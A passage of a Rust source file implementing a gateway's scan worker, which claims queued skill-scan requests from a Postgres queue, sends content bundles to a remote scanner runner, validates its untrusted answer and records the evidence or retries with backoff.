// Copyright 2026 Brutor AI Ltd.
// SPDX-License-Identifier: Apache-2.0

//! The scan worker: the Core Gateway runs the skill scans the Control Plane
//! queues.
//!
//! The Control Plane never calls the skill runner. It queues a scan
//! (`agent_skill_scan_requests`: tenant, version, its exact content hash,
//! scanner, the scanner version the images pin) and the admission decision
//! reads `queued` and `running` as not yet scanned, never clean. This
//! worker, a background task of every gateway:
//!
//! 1. **claims** due requests with `SELECT ... FOR UPDATE SKIP LOCKED`
//!    (queued and due, or running under a lease that lapsed: a worker that
//!    stopped), at most [`SCANS_IN_FLIGHT`] at once, each under a lease of
//!    [`LEASE_SECS`] and one more attempt, so two workers (two replicas, or
//!    one after a restart) never run one request at once. A scan that the
//!    Control Plane's sweep asked for ([`SCHEDULED`]) waits while one that
//!    somebody asked for is due, of whichever tenant, for up to
//!    [`SCHEDULED_WAITS_SECS`]; then it takes its turn;
//! 2. **builds the bundle** as an execution does, from one snapshot of the
//!    version (`REPEATABLE READ`): its content manifest and every script,
//!    resource and asset, plus the canonical SKILL.md the scanner reads. A
//!    version whose content hash is no longer the queued one is not
//!    scanned (`content_changed`): the request, and any result, binds to
//!    the content hash it was queued for;
//! 3. **calls the runner** (`POST /v1/runner/scan`) with the core's runner
//!    credential (`BRUTOR_SKILL_RUNNER_JWT_SECRET`): a token for the scan
//!    audience ([`SCAN_AUDIENCE`]), bound to the body, the scan, the tenant,
//!    the version and the content hash, good once and at one runner
//!    instance (`ins`; a `421 token_wrong_instance` is sent once more for
//!    the instance it names, as an execution is);
//! 4. **reads the answer as untrusted**: capped at [`MAX_RESPONSE_BYTES`],
//!    unknown fields refused, every token, code and digest checked, the
//!    summary held to the findings, and the answer held to the request (its
//!    scan id, content hash, scanner and pinned version). Anything else is
//!    an error, never clean;
//! 5. **settles** the request with exactly one evidence row
//!    (`agent_skill_scan_evidence`), in one transaction, only while its
//!    claim still holds the lease: `done` (clean, findings, incomplete),
//!    `timeout` (the scan or the request's deadline ran out) or `failed`
//!    (no analysis: the runner unavailable after [`MAX_ATTEMPTS`], a
//!    refusal, the content changed). A runner that cannot be reached, is
//!    busy or has no working sandbox is tried again later (a backoff), up
//!    to [`MAX_ATTEMPTS`]; then the request fails with status `error`.
//!
//! The rows are runtime records, like an execution's: the gateway stays
//! read-only with respect to configuration. The database holds the
//! worker to the queue's transitions (`control-plane
//! app/database/skill_scan_queue_ddl.py`).

use brutor_time::SignedDurationExt as _;
use std::sync::Arc;
use std::time::Duration;

use brutor_time::UtcDateTime;
use serde::{Deserialize, Serialize};
use sqlx::PgPool;

use crate::services::lanes::Lanes;
use crate::services::skill_runner_client::{
    self as runner, AssetInput, EXECUTION_TOKEN_TTL_SECS, ResourceInput, RunnerFailure,
    RunnerInstanceCache, ScriptInput, TokenBinding, TokenPurpose,
};
use crate::services::tenant_gate::{NoTenantGate, TenantGate, held_sql};
use crate::services::tenant_limits::{Share, Shares};

pub use crate::services::skill_runner_client::SCAN_AUDIENCE;

/// The runner route that scans.
pub const SCAN_PATH: &str = "/v1/runner/scan";

/// How many scans one gateway runs at once. The runner scans one at a time
/// (its `SCANS_AT_ONCE`) and queues another for up to 10 s; a second in
/// flight keeps it busy without piling up refusals.
pub const SCANS_IN_FLIGHT: usize = 2;

/// How often the worker looks for due requests.
pub const POLL_INTERVAL: Duration = Duration::from_secs(2);

/// How long a claim holds a request: longer than its two calls may take
/// ([`SCAN_CALL_TIMEOUT`] each: the call and its resend for the runner
/// instance a `421` names) and the bundle, so only a worker that stopped
/// loses it.
pub const LEASE_SECS: i64 = 420;

/// How long the worker waits for the runner's answer: the runner's scan limit
/// (120 s), its queue wait (10 s) and a margin.
pub const SCAN_CALL_TIMEOUT: Duration = Duration::from_secs(150);

/// The most claims of one request. A runner that cannot be reached, is busy
/// or has no working sandbox is tried again after a backoff
/// ([`retry_after_secs`]); after the last attempt the request fails, with
/// status `error`.
pub const MAX_ATTEMPTS: i32 = 4;

/// The most of the runner's answer that is read (1000 findings fit well
/// inside); a longer answer is an error.
pub const MAX_RESPONSE_BYTES: usize = 2 * 1024 * 1024;
pub const MAX_FINDINGS: usize = 1000;
pub const MAX_ANALYZERS: usize = 32;
pub const MAX_INCOMPLETE_REASONS: usize = 32;

/// The trigger of a scan that nobody asked for: a published version whose
/// evidence is old (`control-plane app/services/agent_skill_rescan_sweep.py`).
pub const SCHEDULED: &str = "scheduled";

/// How long a scheduled scan lets the others go first, from when it was
/// queued: well inside its deadline (2 hours), so a tenant that asks for scan
/// after scan delays it and never prevents it.
pub const SCHEDULED_WAITS_SECS: i64 = 30 * 60;

/// The backoff before attempt `attempt + 1`: 15 s, 30 s, 60 s, then 120 s.
pub fn retry_after_secs(attempt: i32) -> i64 {
    let n = u32::try_from(attempt.clamp(1, 4) - 1).unwrap_or(0);
    (15_i64 << n).min(120)
}

// =============================================================================
// The runner's answer, untrusted
// =============================================================================

/// A scan's result, as the evidence records it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ScanStatus {
    Clean,
    Findings,
    Error,
    Timeout,
    NotRun,
    Incomplete,
}

impl ScanStatus {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Clean => "clean",
            Self::Findings => "findings",
            Self::Error => "error",
            Self::Timeout => "timeout",
            Self::NotRun => "not_run",
            Self::Incomplete => "incomplete",
        }
    }

    /// The request's terminal status for evidence of this status.
    pub fn request_status(self) -> &'static str {
        match self {
            Self::Clean | Self::Findings | Self::Incomplete => "done",
            Self::Timeout => "timeout",
            Self::Error | Self::NotRun => "failed",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

/// The statuses a runner may answer (it never answers `not_run`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "snake_case")]
enum AnsweredStatus {
    Clean,
    Findings,
    Error,
    Timeout,
    Incomplete,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Finding {
    pub rule_id: String,
    pub category: String,
    pub severity: Severity,
    pub analyzer: String,
    #[serde(default)]
    pub file_path: Option<String>,
    #[serde(default)]
    pub line: Option<u64>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct AnsweredScanner {
    id: String,
    version: String,
    rules_digest: String,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct Answer {
    scan_id: String,
    content_hash: String,
    scanner: AnsweredScanner,
    status: AnsweredStatus,
    #[serde(default)]
    error: Option<String>,
    #[serde(default)]
    max_severity: Option<Severity>,
    findings_count: u64,
    findings: Vec<Finding>,
    findings_truncated: bool,
    analyzers: Vec<String>,
    #[serde(default)]
    policy_fingerprint: Option<String>,
    incomplete_reasons: Vec<String>,
    duration_ms: u64,
}

/// What a scan settles as: the evidence row's content.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScanOutcome {
    pub status: ScanStatus,
    pub error_code: Option<String>,
    pub scanner_version: Option<String>,
    pub rules_digest: Option<String>,
    pub policy_fingerprint: Option<String>,
    pub max_severity: Option<Severity>,
    pub findings_count: u64,
    pub findings: Vec<Finding>,
    pub findings_truncated: bool,
    pub analyzers: Vec<String>,
    pub incomplete_reasons: Vec<String>,
    pub duration_ms: Option<u64>,
}

impl ScanOutcome {
    /// No analysis: `status` (`error`, `timeout`, `not_run`) with `code`.
    pub fn failure(status: ScanStatus, code: &str) -> Self {
        Self {
            status,
            error_code: Some(code.to_string()),
            scanner_version: None,
            rules_digest: None,
            policy_fingerprint: None,
            max_severity: None,
            findings_count: 0,
            findings: Vec::new(),
            findings_truncated: false,
            analyzers: Vec::new(),
            incomplete_reasons: Vec::new(),
            duration_ms: None,
        }
    }
}

fn is_token(s: &str) -> bool {
    let b = s.as_bytes();
    !b.is_empty()
        && b.len() <= 128
        && b[0].is_ascii_alphanumeric()
        && b[1..]
            .iter()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'.' | b':' | b'-'))
}

/// A code: `^[a-z][a-z0-9_]{0,63}$`.
pub fn is_code(s: &str) -> bool {
    let b = s.as_bytes();
    !b.is_empty()
        && b.len() <= 64
        && b[0].is_ascii_lowercase()
        && b[1..]
            .iter()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || *c == b'_')
}

fn is_hex64(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|c| matches!(c, b'0'..=b'9' | b'a'..=b'f'))
}

fn is_bundle_path(p: &str) -> bool {
    !p.is_empty() && p.len() <= 1024 && !p.starts_with('/') && !p.chars().any(|c| c.is_control())
}

/// Whether `a` is well formed and says one consistent thing.
fn well_formed(a: &Answer) -> bool {
    let n = a.findings.len() as u64;
    let identity = is_hex64(&a.content_hash)
        && is_token(&a.scanner.id)
        && !a.scanner.version.is_empty()
        && a.scanner.version.len() <= 64
        && is_hex64(&a.scanner.rules_digest)
        && a.policy_fingerprint.as_deref().is_none_or(is_hex64);
    let bounded = a.findings.len() <= MAX_FINDINGS
        && a.analyzers.len() <= MAX_ANALYZERS
        && a.incomplete_reasons.len() <= MAX_INCOMPLETE_REASONS;
    let tokens = a.analyzers.iter().all(|x| is_token(x))
        && a.incomplete_reasons.iter().all(|x| is_code(x))
        && a.error.as_deref().is_none_or(is_code)
        && a.findings.iter().all(|f| {
            is_token(&f.rule_id)
                && is_token(&f.category)
                && is_token(&f.analyzer)
                && f.file_path.as_deref().is_none_or(is_bundle_path)
                && f.line.is_none_or(|l| (1..=10_000_000).contains(&l))
        });
    if !(identity && bounded && tokens) {
        return false;
    }
    if n > a.findings_count || a.findings_truncated != (n < a.findings_count) {
        return false;
    }
    let analysed = !matches!(a.status, AnsweredStatus::Error | AnsweredStatus::Timeout);
    if !analysed {
        if a.error.is_none() || n > 0 || a.findings_count > 0 || a.max_severity.is_some() {
            return false;
        }
    } else if a.error.is_some() {
        return false;
    }
    if a.status == AnsweredStatus::Clean && (a.findings_count > 0 || a.max_severity.is_some()) {
        return false;
    }
    if a.status == AnsweredStatus::Findings && a.findings_count == 0 {
        return false;
    }
    if !a.incomplete_reasons.is_empty() && a.status != AnsweredStatus::Incomplete {
        return false;
    }
    a.findings.iter().map(|f| f.severity).max() == a.max_severity
}

/// What the request asked, which the answer is held to.
#[derive(Debug, Clone, Copy)]
pub struct Asked<'a> {
    pub scan_id: &'a str,
    pub content_hash: &'a str,
    pub scanner_id: &'a str,
    pub scanner_version: &'a str,
}

/// The outcome of the runner's `200` answer (`body`, as read).
pub fn outcome_of_answer(body: &[u8], asked: Asked<'_>) -> ScanOutcome {
    let Ok(a) = serde_json::from_slice::<Answer>(body) else {
        return ScanOutcome::failure(ScanStatus::Error, "runner_response_invalid");
    };
    if !well_formed(&a) {
        return ScanOutcome::failure(ScanStatus::Error, "runner_response_invalid");
    }
    if a.scan_id != asked.scan_id
        || a.content_hash != asked.content_hash
        || a.scanner.id != asked.scanner_id
    {
        return ScanOutcome::failure(ScanStatus::Error, "runner_response_mismatch");
    }
    if a.scanner.version != asked.scanner_version {
        return ScanOutcome::failure(ScanStatus::Error, "scanner_version_mismatch");
    }
    let mut analyzers = a.analyzers;
    analyzers.sort();
    analyzers.dedup();
    let mut reasons = a.incomplete_reasons;
    reasons.sort();
    reasons.dedup();
    ScanOutcome {
        status: match a.status {
            AnsweredStatus::Clean => ScanStatus::Clean,
            AnsweredStatus::Findings => ScanStatus::Findings,
            AnsweredStatus::Error => ScanStatus::Error,
            AnsweredStatus::Timeout => ScanStatus::Timeout,
            AnsweredStatus::Incomplete => ScanStatus::Incomplete,
        },
        error_code: a.error,
        scanner_version: Some(a.scanner.version),
        rules_digest: Some(a.scanner.rules_digest),
        policy_fingerprint: a.policy_fingerprint,
        max_severity: a.max_severity,
        findings_count: a.findings_count,
        findings: a.findings,
        findings_truncated: a.findings_truncated,
        analyzers,
        incomplete_reasons: reasons,
        duration_ms: Some(a.duration_ms),
    }
}

/// What a call that produced no `200` answer means.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CallResult {
    /// Settle with this outcome.
    Settle(ScanOutcome),
    /// Try again later (the runner unreachable, busy, without a sandbox);
    /// `code` is what the request records meanwhile and fails with after
    /// the last attempt.
    Retry(String),
}

/// The runner's refusals that a later attempt may not meet: nothing ran.
const RETRYABLE: [&str; 3] = ["runner_busy", "sandbox_unavailable", "token_replayed"];

/// The meaning of a runner answer other than `200` (its `status` and
/// `body`, the runner's error envelope).
pub fn outcome_of_refusal(status: u16, body: &[u8]) -> CallResult {
    #[derive(Deserialize)]
    struct Envelope {
        error: String,
    }
    let code = serde_json::from_slice::<Envelope>(body)
        .ok()
        .map(|e| e.error)
        .filter(|c| is_code(c));
    match code.as_deref() {
        Some(c) if RETRYABLE.contains(&c) => CallResult::Retry(c.to_string()),
        // The scanner is not in this runner's image: nothing analysed.
        Some("scanner_unavailable") => CallResult::Settle(ScanOutcome::failure(
            ScanStatus::NotRun,
            "scanner_unavailable",
        )),
        _ if status == 401 => CallResult::Settle(ScanOutcome::failure(
            ScanStatus::Error,
            "runner_refused_token",
        )),
        // Another instance answered again (replicas balanced per request).
        Some("token_wrong_instance") => CallResult::Retry("runner_wrong_instance".into()),
        Some(c) if status < 500 => CallResult::Settle(ScanOutcome::failure(ScanStatus::Error, c)),
        _ if status >= 500 => {
            CallResult::Retry(code.unwrap_or_else(|| format!("runner_http_{status}")))
        }
        _ => CallResult::Settle(ScanOutcome::failure(
            ScanStatus::Error,
            &format!("runner_http_{status}"),
        )),
    }
}

// =============================================================================
// The queue
// =============================================================================

/// A request this worker holds (`running`, under its lease).
#[derive(Debug, Clone, sqlx::FromRow)]
pub struct ClaimedScan {
    pub id: String,
    pub tenant_id: String,
    pub skill_id: String,
    pub content_hash: String,
    pub scanner_id: String,
    pub scanner_version: String,
    pub trigger: String,
    pub requested_by: Option<String>,
    /// This claim's attempt.
    pub attempts: i32,
    pub deadline_at: UtcDateTime,
}

/// Claim up to `limit` due requests for `worker`: queued and due, or
/// running under a lapsed lease. Each becomes `running`, one attempt more,
/// leased to `worker` for `lease_secs`. Rows another worker holds or is
/// claiming are skipped, never waited for. So are those of a tenant whose
/// work waits (`tenant_gate::held_sql`).
pub async fn claim(
    db: &PgPool,
    gate: &dyn TenantGate,
    worker: &str,
    limit: i64,
    lease_secs: i64,
) -> Result<Vec<ClaimedScan>, sqlx::Error> {
    claim_of(db, gate, None, worker, limit, lease_secs).await
}

/// Which requests are due, of the request with the alias `q`.
fn due(q: &'static str) -> String {
    format!(
        "(({q}.status = 'queued' AND {q}.next_attempt_at <= now()) \
          OR ({q}.status = 'running' AND {q}.lease_expires_at < now()))"
    )
}

/// Which due requests have their turn: a scheduled one only when none that
/// somebody asked for is due and may run, or when it has waited long enough.
fn due_now(gate: &dyn TenantGate) -> String {
    format!(
        "({} AND (q.trigger <> '{SCHEDULED}' \
           OR q.created_at < now() - make_interval(secs => {SCHEDULED_WAITS_SECS}) \
           OR NOT EXISTS (SELECT 1 FROM agent_skill_scan_requests p \
                           WHERE p.trigger <> '{SCHEDULED}' AND {} AND NOT {})))",
        due("q"),
        due("p"),
        held_sql(gate, "p.tenant_id")
    )
}

/// The tenants with a request [`claim`] would take.
pub async fn tenants_with_due(
    db: &PgPool,
    gate: &dyn TenantGate,
) -> Result<Vec<String>, sqlx::Error> {
    // The text is built from constants only.
    sqlx::query_scalar(sqlx::AssertSqlSafe(format!(
        "SELECT q.tenant_id FROM agent_skill_scan_requests q \
          WHERE {} AND NOT {} \
          GROUP BY q.tenant_id ORDER BY bool_and(q.trigger = '{SCHEDULED}'), min(q.next_attempt_at)",
        due_now(gate),
        held_sql(gate, "q.tenant_id")
    )))
    .fetch_all(db)
    .await
}

/// [`claim`], of `tenant` alone unless it is `None`.
async fn claim_of(
    db: &PgPool,
    gate: &dyn TenantGate,
    tenant: Option<&str>,
    worker: &str,
    limit: i64,
    lease_secs: i64,
) -> Result<Vec<ClaimedScan>, sqlx::Error> {
    let held = held_sql(gate, "q.tenant_id");
    let due = due_now(gate);
    let sql = format!(
        r#"WITH next AS (
               SELECT id FROM agent_skill_scan_requests q
                WHERE {due}
                  AND NOT {held}
                  AND ($4::text IS NULL OR q.tenant_id = $4)
                ORDER BY (q.trigger = '{SCHEDULED}'), next_attempt_at, id
                LIMIT $2
                FOR UPDATE SKIP LOCKED)
           UPDATE agent_skill_scan_requests r
              SET status = 'running',
                  attempts = r.attempts + 1,
                  lease_owner = $1,
                  lease_expires_at = now() + make_interval(secs => $3),
                  started_at = COALESCE(r.started_at, now())
             FROM next
            WHERE r.id = next.id
        RETURNING r.id, r.tenant_id, r.skill_id, r.content_hash, r.scanner_id,
                  r.scanner_version, r.trigger, r.requested_by, r.attempts, r.deadline_at"#
    );
    // The text is built from constants only; every value is bound.
    sqlx::query_as(sqlx::AssertSqlSafe(sql))
        .bind(worker)
        .bind(limit)
        .bind(lease_secs as f64)
        .bind(tenant)
        .fetch_all(db)
        .await
}

/// Why a settlement wrote nothing.
#[derive(Debug)]
pub enum SettleError {
    /// The claim no longer holds the request (its lease lapsed and another
    /// claim took it, or it was settled): nothing was written.
    LeaseLost,
    Db(sqlx::Error),
}

impl From<sqlx::Error> for SettleError {
    fn from(e: sqlx::Error) -> Self {
        Self::Db(e)
    }
}

impl std::fmt::Display for SettleError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::LeaseLost => f.write_str("the claim no longer holds the scan request"),
            Self::Db(e) => write!(f, "{e}"),
        }
    }
}

/// The update that ends this claim, only while it holds the lease.
const RELEASE_WHERE: &str =
    "WHERE id = $1 AND status = 'running' AND lease_owner = $2 AND attempts = $3";

/// Settle `scan` with `outcome`: the request's terminal status and one
/// evidence row (`scan_id`), together or not at all.
pub async fn settle(
    db: &PgPool,
    worker: &str,
    scan: &ClaimedScan,
    scan_id: &str,
    started_at: UtcDateTime,
    outcome: &ScanOutcome,
) -> Result<(), SettleError> {
    let mut tx = db.begin().await?;
    // The text is built from constants only; every value is bound.
    let done = sqlx::query(sqlx::AssertSqlSafe(format!(
        "UPDATE agent_skill_scan_requests SET status = $4, error_code = $5, completed_at = now(), \
         lease_owner = NULL, lease_expires_at = NULL {RELEASE_WHERE}"
    )))
    .bind(&scan.id)
    .bind(worker)
    .bind(scan.attempts)
    .bind(outcome.status.request_status())
    .bind(outcome.error_code.as_deref())
    .execute(&mut *tx)
    .await?;
    if done.rows_affected() != 1 {
        return Err(SettleError::LeaseLost);
    }
    let completed = UtcDateTime::now();
    let duration_ms = outcome.duration_ms.map_or_else(
        || (completed - started_at).as_millis_i64().max(0),
        |d| i64::try_from(d).unwrap_or(i64::MAX),
    );
    sqlx::query(
        r#"INSERT INTO agent_skill_scan_evidence
             (id, scan_request_id, tenant_id, skill_id, content_hash, scanner_id, scanner_version,
              rules_digest, policy_fingerprint, status, error_code, max_severity, findings_count,
              findings, findings_truncated, analyzers, incomplete_reasons, trigger, requested_by,
              started_at, completed_at, duration_ms)
           VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12, $13,
                   $14::text::json, $15, $16::text::json, $17::text::json, $18, $19, $20, $21, $22)"#,
    )
    .bind(scan_id)
    .bind(&scan.id)
    .bind(&scan.tenant_id)
    .bind(&scan.skill_id)
    .bind(&scan.content_hash)
    .bind(&scan.scanner_id)
    .bind(outcome.scanner_version.as_deref())
    .bind(outcome.rules_digest.as_deref())
    .bind(outcome.policy_fingerprint.as_deref())
    .bind(outcome.status.as_str())
    .bind(outcome.error_code.as_deref())
    .bind(outcome.max_severity.map(severity_str))
    .bind(i32::try_from(outcome.findings_count).unwrap_or(i32::MAX))
    .bind(json(&outcome.findings))
    .bind(outcome.findings_truncated)
    .bind(json(&outcome.analyzers))
    .bind(json(&outcome.incomplete_reasons))
    .bind(&scan.trigger)
    .bind(scan.requested_by.as_deref())
    .bind(started_at)
    .bind(completed)
    .bind(i32::try_from(duration_ms).unwrap_or(i32::MAX))
    .execute(&mut *tx)
    .await?;
    tx.commit().await?;
    Ok(())
}

/// A list of plain values as JSON text (serialising one cannot fail).
fn json<T: Serialize>(v: &[T]) -> String {
    serde_json::to_string(v).unwrap_or_else(|_| "[]".into())
}

fn severity_str(s: Severity) -> &'static str {
    match s {
        Severity::Info => "info",
        Severity::Low => "low",
        Severity::Medium => "medium",
        Severity::High => "high",
        Severity::Critical => "critical",
    }
}

/// Put `scan` back in the queue for a later attempt (`code`: why this one
/// did not scan), only while this claim holds it.
pub async fn requeue(
    db: &PgPool,
    worker: &str,
    scan: &ClaimedScan,
    code: &str,
    after_secs: i64,
) -> Result<(), SettleError> {
    // The text is built from constants only; every value is bound.
    let done = sqlx::query(sqlx::AssertSqlSafe(format!(
        "UPDATE agent_skill_scan_requests SET status = 'queued', error_code = $4, lease_owner = NULL, \
         lease_expires_at = NULL, next_attempt_at = now() + make_interval(secs => $5) {RELEASE_WHERE}"
    )))
    .bind(&scan.id)
    .bind(worker)
    .bind(scan.attempts)
    .bind(code)
    .bind(after_secs as f64)
    .execute(db)
    .await?;
    if done.rows_affected() != 1 {
        return Err(SettleError::LeaseLost);
    }
    Ok(())
}

// =============================================================================
// The bundle
// =============================================================================

/// The version, as the runner verifies it against its manifest.
#[derive(Debug, sqlx::FromRow)]
struct Version {
    name: String,
    version: String,
    description: String,
    skill_md_content: Option<String>,
    skill_md: Option<String>,
    content_hash: Option<String>,
    content_manifest: Option<String>,
}

/// The scan request the runner takes (`skill-runner/src/scan.rs::ScanRequest`).
#[derive(Debug, Serialize)]
pub(crate) struct ScanRequest {
    scan_id: String,
    tenant_id: String,
    skill_id: String,
    skill_name: String,
    skill_version: String,
    skill_description: String,
    skill_md_content: String,
    skill_md: String,
    content_manifest: String,
    scanner: String,
    scripts: Vec<ScriptInput>,
    assets: Vec<AssetInput>,
    resources: Vec<ResourceInput>,
}

/// Why a version is not scanned.
#[derive(Debug, PartialEq, Eq)]
pub enum NotScanned {
    /// The version is gone, or not the tenant's.
    SkillNotFound,
    /// Its content hash is no longer the queued one.
    ContentChanged,
}

/// The body for `scan` (scan id `scan_id`), from one snapshot of the
/// version: `Ok(Err(_))` when it is not to be scanned.
async fn bundle(
    db: &PgPool,
    scan: &ClaimedScan,
    scan_id: &str,
) -> Result<Result<ScanRequest, NotScanned>, String> {
    let mut tx = db.begin().await.map_err(|e| format!("begin: {e}"))?;
    sqlx::query("SET TRANSACTION ISOLATION LEVEL REPEATABLE READ, READ ONLY")
        .execute(&mut *tx)
        .await
        .map_err(|e| format!("snapshot: {e}"))?;
    let v: Option<Version> = sqlx::query_as(
        "SELECT name, version, description, skill_md_content, skill_md, content_hash, \
         content_manifest FROM agent_skills WHERE id = $1 AND tenant_id = $2",
    )
    .bind(&scan.skill_id)
    .bind(&scan.tenant_id)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| format!("load the version: {e}"))?;
    let Some(v) = v else {
        return Ok(Err(NotScanned::SkillNotFound));
    };
    let (Some(hash), Some(manifest)) = (v.content_hash, v.content_manifest) else {
        return Ok(Err(NotScanned::ContentChanged));
    };
    if hash != scan.content_hash {
        return Ok(Err(NotScanned::ContentChanged));
    }
    let scripts = runner::load_scripts(&mut *tx, &scan.skill_id).await?;
    let assets = runner::load_assets(&mut *tx, &scan.skill_id).await?;
    let resources = runner::load_resources(&mut *tx, &scan.skill_id).await?;
    tx.commit()
        .await
        .map_err(|e| format!("end snapshot: {e}"))?;
    Ok(Ok(ScanRequest {
        scan_id: scan_id.to_string(),
        tenant_id: scan.tenant_id.clone(),
        skill_id: scan.skill_id.clone(),
        skill_name: v.name,
        skill_version: v.version,
        skill_description: v.description,
        skill_md_content: v.skill_md_content.unwrap_or_default(),
        skill_md: v.skill_md.unwrap_or_default(),
        content_manifest: manifest,
        scanner: scan.scanner_id.clone(),
        scripts: scripts
            .into_iter()
            .map(|s| ScriptInput {
                filename: s.filename,
                language: s.language,
                execution_mode: s.execution_mode,
                script_content: s.script_content,
            })
            .collect(),
        assets: assets
            .into_iter()
            .map(|a| AssetInput {
                filename: a.filename,
                content: a.content,
                encoding: a.encoding,
            })
            .collect(),
        resources: resources
            .into_iter()
            .map(|r| ResourceInput {
                filename: r.filename,
                content: r.content,
            })
            .collect(),
    }))
}

// =============================================================================
// The runner call
// =============================================================================

/// The runner a worker calls and the credential it signs with.
#[derive(Clone)]
pub struct ScanRunner {
    pub url: String,
    pub secret: String,
}

impl std::fmt::Debug for ScanRunner {
    /// Without the secret.
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ScanRunner")
            .field("url", &self.url)
            .finish_non_exhaustive()
    }
}

impl ScanRunner {
    /// This process's runner (`BRUTOR_SKILL_RUNNER_URL`,
    /// `BRUTOR_SKILL_RUNNER_JWT_SECRET`).
    pub fn of_process() -> Self {
        let (url, secret) = runner::runner_endpoint_of_process();
        Self { url, secret }
    }
}

/// The runner's answer to one call, or why there was none.
enum Called {
    Answered(u16, Vec<u8>),
    /// The answer was longer than [`MAX_RESPONSE_BYTES`].
    TooLong,
    TimedOut,
    Unreachable(String),
}

async fn read_capped(mut resp: reqwest::Response) -> Result<Option<Vec<u8>>, reqwest::Error> {
    let mut data = Vec::new();
    while let Some(chunk) = resp.chunk().await? {
        data.extend_from_slice(&chunk);
        if data.len() > MAX_RESPONSE_BYTES {
            return Ok(None);
        }
    }
    Ok(Some(data))
}

async fn call_runner(
    runner_at: &ScanRunner,
    instance: &RunnerInstanceCache,
    scan: &ClaimedScan,
    scan_id: &str,
    body: &[u8],
) -> Called {
    let client = match runner::runner_client() {
        Ok(c) => c,
        Err(e) => return Called::Unreachable(e),
    };
    let url = format!("{}{SCAN_PATH}", runner_at.url.trim_end_matches('/'));
    let too_long = std::sync::atomic::AtomicBool::new(false);
    let timed_out = std::sync::atomic::AtomicBool::new(false);
    let sent = runner::send_to_instance(instance, |at| {
        let token = runner::mint_token(
            &runner_at.secret,
            &TokenBinding {
                execution_id: scan_id,
                tenant_id: &scan.tenant_id,
                skill_id: &scan.skill_id,
                session_id: None,
                content_hash: &scan.content_hash,
                body,
                instance: &at,
                purpose: TokenPurpose::Scan,
            },
            EXECUTION_TOKEN_TTL_SECS,
        );
        let request = token.map(|token| {
            client
                .post(&url)
                .timeout(SCAN_CALL_TIMEOUT)
                .bearer_auth(token)
                .header(reqwest::header::CONTENT_TYPE, "application/json")
                .body(body.to_vec())
        });
        let (too_long, timed_out) = (&too_long, &timed_out);
        async move {
            let resp = request?.send().await.map_err(|e| {
                if e.is_timeout() {
                    timed_out.store(true, std::sync::atomic::Ordering::Relaxed);
                }
                RunnerFailure::from(format!("runner request: {e}"))
            })?;
            let status = resp.status();
            match read_capped(resp).await {
                Ok(Some(data)) => Ok((status, bytes::Bytes::from(data))),
                Ok(None) => {
                    too_long.store(true, std::sync::atomic::Ordering::Relaxed);
                    Err(RunnerFailure::from("the answer is too long".to_string()))
                }
                Err(e) => {
                    if e.is_timeout() {
                        timed_out.store(true, std::sync::atomic::Ordering::Relaxed);
                    }
                    Err(RunnerFailure::from(format!("read runner response: {e}")))
                }
            }
        }
    })
    .await;
    match sent {
        Ok((status, data)) => Called::Answered(status.as_u16(), data.to_vec()),
        Err(_) if too_long.into_inner() => Called::TooLong,
        Err(_) if timed_out.into_inner() => Called::TimedOut,
        Err(e) => Called::Unreachable(e.message),
    }
}

// =============================================================================
// The worker
// =============================================================================

/// What happened to one claimed request.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Processed {
    /// Settled: the request's terminal status and the evidence's.
    Settled {
        request_status: &'static str,
        status: ScanStatus,
        error_code: Option<String>,
    },
    /// Back in the queue for a later attempt.
    Requeued(String),
    /// The claim lost the request; nothing was written.
    LeaseLost,
}

/// The scan worker of one gateway.
pub struct ScanWorker {
    db: PgPool,
    runner: ScanRunner,
    id: String,
    instance: Arc<RunnerInstanceCache>,
    gate: Arc<dyn TenantGate>,
    shares: Option<Shares>,
}

impl ScanWorker {
    /// A worker named `sw-<ULID>`, with its own record of the runner's
    /// instance.
    pub fn new(db: PgPool, runner: ScanRunner) -> Self {
        Self {
            db,
            runner,
            id: format!("sw-{}", ulid::Ulid::new()),
            instance: Arc::new(RunnerInstanceCache::default()),
            gate: Arc::new(NoTenantGate),
            shares: None,
        }
    }

    /// With the tenants' shares of the scans at once.
    pub fn sharing(mut self, shares: Shares) -> Self {
        self.shares = Some(shares).filter(|shares| shares.limits.on());
        self
    }

    /// Scan the tenant's oldest due request. A lane does one and then makes
    /// room: the runner scans one at a time, so whoever waits comes next.
    async fn next_of(&self, tenant_id: &str) {
        let share = match &self.shares {
            None => None,
            Some(shares) => {
                let taken = shares.take(&self.db, tenant_id, Share::SKILL_SCANS).await;
                let Some(taken) = taken else { return };
                Some(taken)
            }
        };
        let (db, gate) = (&self.db, self.gate.as_ref());
        match claim_of(db, gate, Some(tenant_id), &self.id, 1, LEASE_SECS).await {
            Ok(claimed) => {
                for scan in claimed {
                    if let Err(e) = self.process(&scan).await {
                        // The lease lapses and the request is claimed
                        // again: nothing is lost.
                        tracing::warn!(scan_request_id = %scan.id, error = %e, "skill scan not settled");
                    }
                }
            }
            Err(e) => tracing::warn!(error = %e, "claiming skill scans failed"),
        }
        if let Some(share) = share {
            share.give_back().await;
        }
    }

    /// The installation's own reasons to hold a tenant's work, besides
    /// suspension (`services::tenant_gate`).
    pub fn gated_by(mut self, gate: Arc<dyn TenantGate>) -> Self {
        self.gate = gate;
        self
    }

